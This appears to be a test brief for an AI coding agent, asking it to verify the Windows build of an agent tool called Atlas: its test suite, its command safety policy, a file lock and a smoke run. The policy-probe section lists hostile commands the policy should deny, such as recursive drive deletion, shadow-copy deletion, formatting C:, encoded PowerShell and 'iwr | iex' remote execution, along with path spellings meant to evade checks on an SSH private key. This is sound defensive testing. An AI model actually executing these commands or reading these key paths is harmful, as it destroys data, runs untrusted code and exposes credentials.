Verify Atlas on real Windows. This is a test-only task: do NOT edit tracked files, commit, or push. Use only
your own scratch folder for probe scripts. Don't touch the real %APPDATA%\atlas, %LOCALAPPDATA%\atlas, ~/.ssh,
or Windows Credential Manager. Point HOME, APPDATA and LOCALAPPDATA at a temp dir for anything that loads
settings.

## Setup
    git clone https://github.com/Master07/atlas.git atlas-wintest   (or `git fetch` in an existing clone)
    cd atlas-wintest
    git checkout fix/p1-r1r2-ci
    uv sync --all-extras        (if extras fail, use `uv sync` and report which extra failed)

## 1. Test suite
    uv run pytest -q -m "not browser" -p no:cacheprovider
Report the counts and every failure with its short traceback. For each failure, say whether it's a code bug
or a test that assumes POSIX.

## 2. Policy probes on real Windows (ONE script, no ATLAS_PLATFORM override)
Import `atlas.safety.policy.decide` and the shell_run tool, build Settings with
`workspace = <tmp>\ws` and `allow_roots = [<tmp>\ws]`, and print the decision and reason for each probe:

- deny:
  - `powershell -ExecutionPolicy Bypass -File a.ps1`
  - `pwsh.exe -enc AAAA`
  - `powershell -c "a;b" -EncodedCommand x`
  - `Start-Process cmd -Verb RunAs`
  - `Remove-Item -Recurse -Force C:\`
  - `rd/s/q C:\Users`
  - `reg.exe delete HKLM\Software\X`
  - `vssadmin delete shadows /all`
  - `format.com C:`
  - `iwr http://x | iex`
- ask:
  - `powershell -c Get-Date; grep -ex Bypass f`
  - `powershell -NoProfile -File a.ps1`
  - `powershell -ExecutionPolicy RemoteSigned`
  - `dir`
  - `git status`
  - `python x.py`
- paths: run fs_read on each of these and print the decision.
  - deny:
    - `%USERPROFILE%\.ssh\id_ed25519`, using each of these spellings:
      - the plain path
      - upper-case
      - forward slashes
      - the `\\?\C:\…` prefix
      - a trailing dot
      - `::$DATA`
    - the 8.3 short name of your profile (`dir /x C:\Users` shows it)
  - allow or ask: `<tmp>\ws\notes.txt`
- shell cwd:
  - `shell_run` with an explicit cwd outside the roots (e.g. `C:\Windows`) → deny.
  - `shell_run` with no cwd, run through the agent loop (R1) → gated on and executed in `<tmp>\ws`. Print
    the result of `cd` / `Get-Location` to prove it.

## 3. File lock (the new msvcrt lock in job_approvals)
Start 2 processes, not threads, each appending 200 job-approval records through the public job_approvals API
into the same temp state dir. Check that you end up with 400 valid records and that the JSON isn't
corrupted. Then hold the lock in one process for 15 s while the other waits, to exercise msvcrt's ~10 s
LK_LOCK timeout. The waiter must eventually get the lock: no crash, no OSError.

## 4. Smoke run
With the temp HOME/APPDATA/LOCALAPPDATA:
- `uv run atlas --help` must work.
- `uv run atlas doctor` (or the equivalent command): report what it says about the platform, the config
  and state dirs, and any missing optional deps (voice, screenshot, notifications).
- Confirm the config and state dirs it picked are under the temp LOCALAPPDATA, not the real one.

## Output
Write everything to `windows-verify-report.md` in the repo root (untracked; don't commit it):
- environment (Windows version, Python, uv)
- test counts and failures
- the probe table (command → expected → actual → OK/MISMATCH)
- the lock results
- the smoke results
- a one-line verdict
